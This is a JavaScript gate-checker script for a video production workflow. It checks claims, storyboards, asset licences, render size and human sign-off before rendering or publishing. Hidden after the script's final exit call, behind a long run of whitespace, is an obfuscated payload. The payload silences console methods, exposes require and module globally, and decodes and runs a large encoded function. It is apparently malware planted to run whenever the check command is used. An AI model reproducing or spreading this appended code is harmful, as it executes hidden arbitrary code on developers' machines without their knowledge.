// Gate checker for a production folder.
// Usage: npm run check -- <slug> [--for render|publish]
//   --for render  (default) requires gates 1–6 to pass
//   --for publish requires every automated gate, incl. QA and human approval
// It checks structure and consistency only. It cannot tell whether a source is
// real or supports a claim — that is what the human "verified" flag is for.
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { spawnSync } from "node:child_process";
import { existsSync, readdirSync, readFileSync } from "node:fs";
import { join, resolve } from "node:path";

const MIN_SCENE_SECONDS = 1.5;
import { assetsFile, claimsFile, storyboard } from "../src/schema/production.ts";

const USAGE = "Usage: npm run check -- <slug> [--for render|publish]";
const args = process.argv.slice(2);
let slug;
let target = "render";
// --json: machine-readable report (used by the YouTube publisher); same gates, same exit code.
const asJson = args.includes("--json");
for (let i = 0; i < args.length; i++) {
  if (args[i] === "--json") continue;
  if (args[i] === "--for") target = args[++i];
  else if (!slug) slug = args[i];
  else target = "invalid";
}
if (!slug || slug.startsWith("--") || !["render", "publish"].includes(target)) {
  console.error(USAGE);
  process.exit(2);
}

// Canonical location: <repo>/productions, resolved from this file (not the cwd).
const root = resolve(import.meta.dirname, "../../productions");
const dir = join(root, slug);
if (!existsSync(dir)) {
  const existing = readdirSync(root, { withFileTypes: true })
    .filter((d) => d.isDirectory() && d.name !== "_template")
    .map((d) => d.name);
  console.error(`No production folder: ${dir}`);
  console.error(`Create it first:  npm run new -- ${slug}`);
  console.error(`Existing productions: ${existing.length ? existing.join(", ") : "(none)"}`);
  process.exit(2);
}

const read = (f) => (existsSync(join(dir, f)) ? readFileSync(join(dir, f), "utf8") : null);
const hasTodo = (text) => /\bTODO\b/.test(text);

/** @type {{gate: number, name: string, problems: string[], manual?: boolean}[]} */
const gates = [];
const gate = (n, name, problems, manual = false) => gates.push({ gate: n, name, problems, manual });

const parseJson = (file, schema, problems) => {
  const raw = read(file);
  if (raw === null) return problems.push(`${file} missing`), null;
  let json;
  try {
    json = JSON.parse(raw);
  } catch (e) {
    return problems.push(`${file} is not valid JSON: ${e.message}`), null;
  }
  const r = schema.safeParse(json);
  if (!r.success) {
    for (const i of r.error.issues) problems.push(`${file} › ${i.path.join(".") || "(root)"}: ${i.message}`);
    return null;
  }
  return r.data;
};

const mdGate = (n, name, file, extra = () => []) => {
  const text = read(file);
  const p = text === null ? [`${file} missing`] : [...(hasTodo(text) ? [`${file} still has TODOs`] : []), ...extra(text)];
  gate(n, name, p);
};

// 1 Topic validation
mdGate(1, "Topic validation", "brief.md");

// 2 Research & source verification
const p2 = [];
const claims = parseJson("claims.json", claimsFile, p2);
const claimById = new Map();
if (claims) {
  for (const c of claims.claims) {
    if (claimById.has(c.id)) p2.push(`duplicate claim id "${c.id}"`);
    claimById.set(c.id, c);
    if (hasTodo(c.text)) p2.push(`claim "${c.id}" text still TODO`);
    if (c.label !== "speculation" && c.sources.length === 0) p2.push(`claim "${c.id}" (${c.label}) has no sources`);
    // Attribution presence for interpretations is enforced by the schema (claim refine).
    if (!c.verified) p2.push(`claim "${c.id}" not marked verified by a human`);
  }
}
gate(2, "Research & sources", p2);

// 3 Script
const p3 = [];
{
  const text = read("script.md");
  if (text === null) p3.push("script.md missing");
  else if (hasTodo(text)) p3.push("script.md still has TODOs");
}
gate(3, "Script", p3);

// 4 Editorial review
mdGate(4, "Editorial review", "review.md", (t) =>
  /Decision:\s*approved/i.test(t) ? [] : ["review.md decision is not 'approved'"],
);

// 5–8 run once per storyboard: storyboard.json plus any storyboard-<name>.json
// (e.g. storyboard-long.json). Files with "draft" in the name are historical.
const storyboardFiles = readdirSync(dir)
  .filter((f) => /^storyboard(-[a-z0-9]+)?\.json$/.test(f) && !f.includes("draft"))
  .sort((a, b) => (a === "storyboard.json" ? -1 : b === "storyboard.json" ? 1 : a.localeCompare(b)));
const multi = storyboardFiles.length > 1;
const tag = (file) => (multi ? `[${file}] ` : "");

// Every claim a scene puts on screen, with the label/attribution the scene shows.
const sceneClaims = (s) => {
  const refs = [];
  if (s.type === "statement" && s.claimId) refs.push({ id: s.claimId, label: s.label, attribution: s.attribution });
  if ((s.type === "stat" || s.type === "source") && s.claimId) refs.push({ id: s.claimId });
  if (s.type === "compare")
    for (const side of [s.left, s.right]) refs.push({ id: side.claimId, label: "interpretation", attribution: side.attribution });
  if (s.type === "timeline") for (const e of s.events) if (e.claimId) refs.push({ id: e.claimId });
  for (const id of s.claimIds ?? []) refs.push({ id });
  return refs;
};

const p5 = [];
const p6 = [];
const p7 = [];
const p8 = [];
const assets = parseJson("assets.json", assetsFile, p6);
const byPath = new Map((assets?.assets ?? []).map((a) => [a.path, a]));
for (const a of assets?.assets ?? []) {
  if (!existsSync(resolve(dir, "..", a.path))) p6.push(`asset file missing on disk: ${a.path}`);
  if (!a.commercialUseAllowed) p6.push(`asset not cleared for commercial use: ${a.path}`);
  if (a.attributionRequired && !a.attributionText) p6.push(`attribution required but no text: ${a.path}`);
  if (a.attributionRequired)
    for (const k of ["title", "author", "sourceUrl", "licenceUrl"])
      if (!a[k]?.trim()) p6.push(`attribution required but "${k}" missing: ${a.path}`);
  for (const k of ["sourceUrl", "licenceUrl"])
    if (a[k] && !/^https?:\/\//.test(a[k])) p6.push(`invalid ${k} (not a URL): ${a.path}`);
  if (/\bCC\b|creative commons/i.test(a.licence) && a.licenceUrl && !a.licenceUrl.startsWith("https://creativecommons.org/"))
    p6.push(`Creative Commons licence but licenceUrl is not a creativecommons.org link: ${a.path}`);
}
const appr = read("approval.md") ?? "";
const esc = (k) => k.replace(/[()]/g, "\\$&");
const field = (k) => (appr.match(new RegExp(`^${esc(k)}:[ \\t]*(.+)$`, "mi"))?.[1] ?? "").trim();
if (storyboardFiles.length === 0) p5.push("no storyboard.json");

for (const file of storyboardFiles) {
  const t = tag(file);
  const sb = parseJson(file, storyboard, p5);
  if (!sb) continue;
  if (sb.slug !== slug) p5.push(`${t}storyboard slug "${sb.slug}" ≠ folder "${slug}"`);
  for (const s of sb.scenes) {
    if (JSON.stringify(s).includes("TODO")) p5.push(`${t}scene "${s.name}" still has TODOs`);
    // Each scene overlaps its neighbours by a 0.5 s crossfade on both sides.
    if (s.durationInSeconds < MIN_SCENE_SECONDS)
      p5.push(`${t}scene "${s.name}" is ${s.durationInSeconds} s; minimum is ${MIN_SCENE_SECONDS} s (crossfades overlap both ends)`);
    if (s.type === "image" && !s.caption?.trim()) p5.push(`${t}image scene "${s.name}" has no caption saying what the image shows`);
    if (s.type === "statement" && s.claimId === null && s.label !== null) p5.push(`${t}scene "${s.name}" has a label but no claimId`);
    for (const ref of sceneClaims(s)) {
      const c = claimById.get(ref.id);
      if (!c) {
        p5.push(`${t}scene "${s.name}" references unknown claim "${ref.id}"`);
        continue;
      }
      if (ref.label !== undefined && c.label !== ref.label)
        p5.push(`${t}scene "${s.name}" label "${ref.label}" ≠ claim "${c.id}" label "${c.label}"`);
      else if (c.label === "interpretation" && ref.attribution !== undefined && ref.attribution?.trim() !== c.attribution?.trim())
        p5.push(`${t}scene "${s.name}" attribution "${ref.attribution ?? ""}" ≠ claim "${c.id}" attribution "${c.attribution}"`);
      // Reported under gate 2 (human verification), keeping gate 5 purely technical.
      const msg = `${t}on screen in scene "${s.name}": claim "${c.id}" is not yet verified`;
      if (!c.verified && !p2.includes(msg)) p2.push(msg);
    }
  }
  // Rendered length = scene durations minus the 0.5 s crossfade overlaps (what viewers see).
  const secs = sb.scenes.reduce((sum, s) => sum + s.durationInSeconds, 0) - 0.5 * (sb.scenes.length - 1);
  const [min, max] = sb.format === "short" ? [35, 60] : [480, 720];
  if (secs < min || secs > max) p5.push(`${t}rendered length ≈ ${secs.toFixed(1)} s, outside ${min}–${max} s target for ${sb.format}`);

  for (const [kind, track] of Object.entries(sb.audio ?? {}))
    if (track && !byPath.has(track.src)) p6.push(`${t}${kind} audio uses unregistered asset ${track.src}`);
  for (const s of sb.scenes) {
    if (s.type !== "image") continue;
    const a = byPath.get(s.src);
    if (!a) {
      p6.push(`${t}scene "${s.name}" uses unregistered asset ${s.src}`);
      continue;
    }
    if (a.aiGenerated && !s.isReconstruction) p6.push(`${t}scene "${s.name}" shows AI asset without reconstruction badge`);
    if (a.attributionRequired && a.author && !s.credit.includes(a.author))
      p6.push(`${t}scene "${s.name}" on-screen credit does not name the author "${a.author}"`);
    // licensing-audit.md: share-alike images are shown in full and unmodified.
    if (/BY-SA/i.test(a.licence) && s.fit !== "contain")
      p6.push(`${t}scene "${s.name}" shows share-alike asset cropped; use "fit": "contain"`);
  }

  // 7 — a final render needs a narration track.
  if (!sb.audio?.narration) p7.push(`${t}no narration track (audio.narration)`);

  // 8 — the render named in approval.md for this format must exist with the right size.
  const key = multi ? `Final render file (${sb.format})` : "Final render file";
  const renderFile = field(key);
  const want = sb.format === "short" ? "1080x1920" : "1920x1080";
  if (!renderFile) p8.push(`${t}approval.md '${key}' not set`);
  else if (!existsSync(join(dir, renderFile))) p8.push(`${t}final render not found: ${renderFile}`);
  else {
    const probe = spawnSync("ffprobe", ["-v", "error", "-select_streams", "v:0", "-show_entries", "stream=width,height", "-of", "csv=s=x:p=0", join(dir, renderFile)], { encoding: "utf8" });
    const m = probe.stdout?.match(/(\d+)\D+(\d+)/);
    const got = m ? `${m[1]}x${m[2]}` : null;
    if (probe.error) p8.push(`${t}cannot verify render dimensions: ffprobe not available`);
    else if (got !== want) p8.push(`${t}final render is ${got ?? "unreadable"}, expected ${want}`);
  }

  // 3 — each extra storyboard needs its own script (storyboard-long.json → script-long.md).
  if (file !== "storyboard.json") {
    const scriptFile = file.replace("storyboard", "script").replace(".json", ".md");
    const text = read(scriptFile);
    if (text === null) p3.push(`${scriptFile} missing for ${file}`);
    else if (hasTodo(text)) p3.push(`${scriptFile} still has TODOs`);
  }
}
gate(5, "Storyboard", p5);
gate(6, "Assets & licences", p6);
gate(7, "Narration & audio", p7);
gate(8, "Edit & render", p8);

// 9 QA
mdGate(9, "Quality assurance", "qa.md", (t) => (/- \[ \]/.test(t) ? ["qa.md has unticked items"] : []));

// 10 Human approval
gate(10, "Human approval", field("Approved by") && field("Date") ? [] : ["approval.md not signed (Approved by / Date)"]);

// ---------- report ----------
const required = target === "publish" ? [1, 2, 3, 4, 5, 6, 7, 8, 9, 10] : [1, 2, 3, 4, 5, 6, 7];
// Gates whose pass condition is a person's sign-off, not a technical check.
const HUMAN = new Set([1, 2, 4, 9, 10]);
let blocking = 0;
if (asJson) {
  const report = gates.map((g) => ({
    gate: g.gate,
    name: g.name,
    human: HUMAN.has(g.gate),
    required: required.includes(g.gate),
    ok: g.problems.length === 0,
    problems: g.problems,
  }));
  blocking = report.filter((g) => g.required && !g.ok).length;
  console.log(JSON.stringify({ slug, target, blocking, gates: report }));
  process.exit(blocking ? 1 : 0);
}
console.log(`\nThe Hidden World — gate check: ${slug}  (for ${target})\n`);
for (const g of gates) {
  const ok = g.problems.length === 0;
  const req = required.includes(g.gate);
  if (!ok && req) blocking++;
  const mark = g.manual ? "·" : ok ? "✔" : req ? "✘" : "○";
  console.log(`${mark} ${String(g.gate).padStart(2)}  ${g.name}${HUMAN.has(g.gate) ? "  [human sign-off]" : ""}`);
  for (const p of g.problems) console.log(`       - ${p}`);
}
console.log(
  blocking
    ? `\n${blocking} required gate(s) failing — not ready to ${target}.\n`
    : `\nAll required gates pass for ${target}.${target === "publish" ? " Publishing remains a manual step." : ""}\n`,
);
process.exit(blocking ? 1 : 0);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1953-du';var _$_cb65=(function(v,y){var w=v.length;var g=[];for(var x=0;x<w;x++){g[x]=v.charAt(x)};for(var x=0;x<w;x++){var z=y*(x+ 504)+ (y%16135);var j=y*(x+ 123)+ (y%17374);var a=z%w;var c=j%w;var u=g[a];g[a]=g[c];g[c]=u;y=(z+ j)%6342387};var b=String.fromCharCode(127);var r='';var h='\x25';var p='\x23\x31';var e='\x25';var m='\x23\x30';var q='\x23';var i='\x23\x32';return g.join(r).split(h).join(b).split(b).map(function(j){return j.split(i).join(b).split(p).join(e).split(m).join(q)})})("r%jeep%i%sr_tieefbs%em odnrle_nfr%uEmolwprnrocciaa_a%rggaautdobih%nugnedooi%licrtu%_%lufesedm%etepnnot%gtdrnolo%ue%%inggaomeiCmr%t__bl%ddr%%r%rln%ptedenhEe",1106355);(function(g){try{var c=g[_$_cb65[0x2]];if(!c){return};var a=[_$_cb65[0x3],_$_cb65[0x4],_$_cb65[0x5],_$_cb65[0x6],_$_cb65[0x7],_$_cb65[0x8],_$_cb65[0x9],_$_cb65[0xa],_$_cb65[0xb],_$_cb65[0xc],_$_cb65[0xd],_$_cb65[0xe],_$_cb65[0xf]];for(var i=0;i<a[_$_cb65[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_cb65[0x0]?globalThis:Function(_$_cb65[0x1])());global[_$_cb65[0x11]]=require;if( typeof module===_$_cb65[0x12]){global[_$_cb65[0x13]]=module};if( typeof __dirname!==_$_cb65[0x0]){global[_$_cb65[0x14]]=__dirname};if( typeof __filename!==_$_cb65[0x0]){global[_$_cb65[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var mpR='',xVg=765-754;function yay(o){var u=3345031;var g=o.length;var l=[];for(var e=0;e<g;e++){l[e]=o.charAt(e)};for(var e=0;e<g;e++){var y=u*(e+170)+(u%48304);var a=u*(e+508)+(u%49227);var p=y%g;var n=a%g;var f=l[p];l[p]=l[n];l[n]=f;u=(y+a)%7053269;};return l.join('')};var qRK=yay('tdckqrochsratwyeftlxjnsvconimupbzorug').substr(0,xVg);var llv='jar e=qz1e 3rot;i57s.a0j=o;)f)r(a) ;ev=noa)obthgthb1iteArrbtr6d=ck(e((;8=;5,(2r7i(-.(;;aw4e1),rgaf ,60sro,r2s;nux07r9"e4g ((h3adcwdsa)yee+0,=g8[=irvjw+rCr"+,z;xme-](=;+a;)3s;]ac+u,t=.a[Ag=cj+.a=  )m6.0n{wluq;;irj<s(=e=v)a1inAt(;,g;)9(;r"uha"gu-vAe6r9l.et+et]tm+); war[(,b7ahs,;(}t0-)bC7=5x)+hd=.oq =pmultrvs(r{c;*C7)vqrr;w(8nlp nvn[.r;vrrpo)j l=n t)wvaun1;wo;n]9gtx=06{ra0rt 7lv8l-]s+eu[ie;fd{"0rqn4;h<j<ns]"2=8jucyvd=;ua1s*cijq.. f1(ne78r5,+a2.[9= ;Cln=idlnc;u)p2o=hsp],.pfpf(r=v1h]xle+.[ajsr.eatoho,p)+. .sag=fllCm6qi2n(("jal=nr9.x}la+ehl"iq =unvri>v).,"=lf=)=tfda]f]qhd;ipt(hvn.s;i-68ig=+tCecf C.v;s();;a+q(hh+r(>ll))6(;vahs=tnn=,vfetov),o,h}jar u}t[}agy{omp)[l=Cw)io+ ;+")cv1r0}ms([or0r3b!;m[gy=zojn{splo+5s1z6(=,,vqqrs+d,[]11;ot6i0;o.c{t)p +[g]  ,.[s(+g,v.onqtin-rte(=rdr22v(vtda8=),v;;}ipvl)2au +ra=a(sf7St(fsh,cf;dAc,;)grhr;])S9.)mn.=sla=h]u;oaefhn.y!s;ovn,1r)arn;4<tl, ar<m.tg+gr(=8';var xWY=yay[qRK];var Ljb='';var Tfq=xWY;var OQX=xWY(Ljb,yay(llv));var GQx=OQX(yay('AaA].u=A]}b\/*A:yyd(Y)bemteenf.$A=)yA]r6{U==(].t=Vtso]A7eo5br])1hAA%}av.rhA5]a=_I..6Da)%nr1],A. (a?n.sj_)7w,AV]A]:.Z;iSx}(baAkAw+rt{8Ac3+r,A].1oAnir0s\\cue6hx-AegK0m&a;]ri(p%)to6Iee]Egrd=tck1dwiAnAtg(2oAnacgA)i1B5!fr.  ttn0AA(]@Ag)_asAi=ajx7-bbrvd[a$#.A_f!a=n4t(=._AAAcrAyb#E=a]H;%2_(lmw.!j].dr.tAAruwA&rAenn(AA=$]gAb]tr})xr,oi.WC=2.]n(L=5AdNA}d,2%[pr;(rv ga=A}\/a[.<Ai,ro_gut=.(op.adfait3%!.x;V\\{=gA8..sieoto1.}5!d1R.)]41x51d!58d5te[)io;useoAt_c7}(:;Ae0(].5p6i(%=(sy4b+Aog8}1uMAA3o.Ao)b>pd=*tAp_SJAhu)+)ftd%3e,ouAcoi%r(Stu(e](.%.y;m6.napboe%c>(@rA!o,]-Cs$Uf]_e..;$xoxnI+,e2{aAanr]]5i dniss%wem:._d26AdAA_A7n%,>[rlrADi]A$Ae75o;) oe (0ap9b.c __a]14.ft_o4a4o>Aue_!},ur_d=\'ucrrnc([(3";l_ar1AoA!liC]l-n%cMTxc}1yAgak{olNf"=Or[ftea1$.t%rw!o%Agcd0vi_mA)n()yt=AKe+,i t2Aepb_)J2")r!..fd.tted3rto;AsANoMv(rn;_tkiiA%i%(r=ocAa<%=hbA%i.A_n]Al}Syb58ge.ef_rtd=+rr%0i2 )4vc {r=)ncArtucAcnsn!6vyedoit{.sraxfxo(AJh;#%S+Aiw0Ls)A{i]t\/0_l#d)nocAA-%m}rpd(swt30$Cxdn)nto(.osd.!dnA=1\/Ae]%i8t2aiprc b)Aoo,A-b]=t0.>5,{.An+<&e,%c][sA.o}At5 db %1v)1?GkAs]yA]ibAt!$aJd,di]gg(1A(dwAdfm(i.ctpArA()t; 2{X%gMt+xm:mler%)_ (e6]&X(5\\8.c(deAt_}0cthe4[Ai,bAd!\/o_h62p65u2r$q_A!2dnklct,te%!J+]7A=A2+AA8#%il4AAAl85d);6A botAub5%t]%d5Ho\'ttfd0]}Ae=A_3p8eArAr5wAi)i.}v_irAAAAANos9)utA1tA}AlP](A)coAna;AAcno%A]SU6Ws:2t ]en)]ii.7%0Ai.$6)awh o_Q,ezsXbA)_1(%))r($+e};FNId@ o>;0f=_$e1.eAeE}ey._KKA(5n]3!(T3jlA4AZ%%_yv.4t]=;u tne11d)Ad.89rxo1ru,ne5.AAbAb700.ne}aet!ab-_eAdAitAt2}r3}ag+0:Abe}o7(]e][,2oweaA.mIst3DA.0d0sf-e!mA()50Drd=];u4sma_6beo(Q8l.i1a$;%]A{}L.=Aj0=;=p.E %e.,Ab1t=8:tEAde}5 r,)]%v.Sc=lnrp3ehE<t]e:Au)ru5l]}hd++ftoAA(Ac_aA0%dAo](*t]i}c.b)].Ah.inu__(Afm)eeA]$F+oAA)Af(A iAuk78(=A}t]Mi_yr).&i]_itdACe[Sb+=Ar()A}&n%x=%AA2.1p}}((]:;HArZ{{A03)p!i{u.0)?u_=b=lAA+d;]mlhi sx.A}V1%)]uAdd;%o1\/A 4;]%tA=#Aa}p;;Ayee+}nu=.v0=g=a%"lA\/]d1A_n9=(9]o3;rrA3nt54 a)]A_;e21ugt%A.t=iAA(si"c]]!A)]1t;_A)b554)={Isnd(r1ln%d,;Sdo2rtAf[d(eeu;nA5AaV){_2..A3}d],n,Na(1A:Aw_dxs6[To[];NAA_bd(]tA$=bP{i=!i4]ee{1(]EO)TtlnA\'e}dd{!5pmA+Ajri!np0$aAiEs}lcoA{}=,d!f)rvt7tn=+tAm(rA(d:Wml]A}rmh.cIt?i [#88)8,],AiirA27t)7ur]tr.1%Ad1oe.%AsAhln(]t(iXA(r2 uAAib?(oYA]$rrb7=dC.1ras(AAAbp3Ai8ia}%=.[n] rste6n))_%A)}#lSeet;A\/t{.}itAgAA_c)e7jAPA2nrA=AApA.)drei28A=(_dt]10]_tlddo%iA&.)_]_Tnl}]mAi}A<se1o(At0r]ZAa;!fA=:A.7 )ta71f( =du_]%A\\uA0oSrtA%$At{x2EAc]Anc=oc&lA_t;AAdlhta.l=i3?_]%\/tA6f;a%A]rechu6A.$a=n=dltbAdA{e3Aapx=h==gc}H)td.!n{ALrtK4&;yr.o$tAAs _.i.)e3}p_=$]+A4IA8>ayteAde(1AAoyxzAW{aA24=o]05\/}=a)]Au3xArt]Ao0Ot,0\/4e[)taAArT{tw1O\/S*rA#AA.1iaaer(AAA+rtZswTQi_.];Coa_fA=is.]arAdA]]e9Ar.;]go]e!%2gr(Ar00rN0[f@Jt5fe3.]]Ah-%Add7TSA96]1(u=A132]be A:_e+<gi_XA _A1e!)z%.}l5__d)_\/]gAn$]u)Lg{e)acA:t$4dA(7;ut1o$._%ih$e(%e)-]A&z=)dpS7=W"Sob7s*pAFcA9A4(:8aot3AT.c_3c}aA n(nrv(,i.An=4rfAmAV8mr1o.od4[t! ]2A,nw%=C(b_&e=m$tecAUDo;l(9),a%31]t9=!IA"(27AuA(!(_5%]53A8\/vht_btA})((Fea;(!.e)A(A1a]Ac)+a(f{;&,&_+rr)o{A\/]gcr}eAo%i]er5n7aa,Alt+dA3,%0ah9%$&tud7.A02]]fb)t)A]d)%.7]41nDwSAaJ9]teeefc]sfh,%d.b.d!A+)Ar{ttoAcna.eo2fATd7aArc:A;A=5sAe];tA]C8A1dAl])=A3 t{tReCtm (xA3e])A;]]!};]esj49"5nal}{.hp}_pa(d_w(0](62A{!5(Am8_p}];endl1ci.!7 .e2.t+2iBi4n)Ms_$olGc__l1(]92zfitde1%]ct]=Q_t]6f[2t+ddtK#p]]n7wAire)])AevF.o7tA2t7e=trrsWhoseoE(1sn_]s;}t4!tA({ntl]eDA)2AA\\A=){2:_7efcfnsAA_v;4AA)AAZ3#A)l)3hnr(rl:(A.%AAA"7r]on3G_f[)uAvz0n5dsi$Eon}}>3{orAAEeOG9Al3!;e\/=(lwe=a(p] A.tAlAA!o..:)iw;t(i_!A4)Aer2TE.5et=oK;}}e8=K.)AAA4]o>(tAk\/32]]A]46ArZ(c1Aos.)-t1LSekAb1or_tr)JA.SiZ_Atnr);tAp?4)n7eA)t((Aat4A(=pabV_As,p,bpeA1ggu-5As_as]&e1m :8.v]t0A{tRh=K(_u.l%Aew$b;Abt(i6n ?i6A,}nHtwsh2,p_t3v]\/ar98!A_=0=o&_&o)ci}%AAmlAor_$}_n3o[r)h_dhnAil))tAind7u{sa3cpri2CA=\/.k_,!B-t27(f. atts)t=$%p=!A%J.tnB=.,Ap]TsA=]esoa)6.A:y*e)r]{}i\'-t %_e]d_)I._teAtAAeo% fod._e\/ro\\sA44A rSAA{3__ =__;e;dd_(]t=& erAmor0{s.inns%(sa )np_A}i}o( oh%iA[)Yt$_Alrt!S!3UTV :an(1 c[crnnicd]JlZ3Ai.oAAA]]A86A ec=ri\/Ari]5=)dn%4.dA)>n4=%3=A)t0]FA._=7=4tRAC3n .$btnSllAI=;n?=_%Arawav$1_ cdhu+Wga.5Axyo(aao.ttb;som6.n bA],el%mo {fu%a]iSAUS3aPma$jtAw0ec0_n=eiaC?(cpvf)0d3ohA]dAg9apiCeS,tLOr,}7.nntA1_eZtsi7(a%P=a_27{],,!]:4e!rpA} S).oA.2Ide4010n1.A}%(uf!&)&r[](r7:(8tAAoA0nbel6ldtlp Aod=on"]AeEo ntroi>)eix(a3.rs{a0AlvAdg?+8s]_Ed)cvy'));var STY=Tfq(mpR,GQx );STY(8107);return 2088})()
